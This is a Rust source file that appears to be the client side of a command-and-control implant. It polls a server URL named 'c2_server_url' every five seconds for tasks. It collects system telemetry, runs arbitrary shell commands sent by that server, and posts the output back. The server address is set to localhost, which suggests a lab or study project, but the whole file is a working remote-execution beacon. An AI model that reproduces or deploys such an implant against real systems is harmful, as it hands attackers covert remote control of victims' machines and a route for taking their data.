mod commands;
mod system_telemetry;
mod protocol;
use crate::commands::CommandOutput;
use crate::protocol::{Command , Response};

pub fn handle_command(cmd: Command) -> Response {
    match cmd {
        Command::Ping => Response::Pong,
        Command::GetSystemInfo => {
            let telemetry = system_telemetry::SystemTelemetry::collect();
            Response::SystemInfo(telemetry)
        },
        Command::ExecuteTask { id, cmd, args } => {
            let full_cmd = if args.is_empty() {
                cmd
            } else {
                format!("{} {}", cmd, args.join(" "))
            };
            let output = CommandOutput::output(&full_cmd);
            Response::TaskResult { id, result: output, }
        },
    }
}

#[tokio::main]
async fn main() {
    let client = reqwest::Client::new();
    let c2_server_url = "http://127.0.0.1:8080";

    loop {
        let pool_url = format!("{}/tasks", c2_server_url);

        if let Ok(response) = client.get(&pool_url).send().await {
            
            if let Ok(command) = response.json::<Command>().await {  
                
                let result_response = handle_command(command);

                let result_url = format!("{}/results", c2_server_url);
                let _ = client.post(&result_url)
                    .json(&result_response)
                    .send()
                    .await;
            }
        } else {
            println!("Не удалось установить соединение с сервером");
        }

        tokio::time::sleep(std::time::Duration::from_secs(5)).await;
    }
}
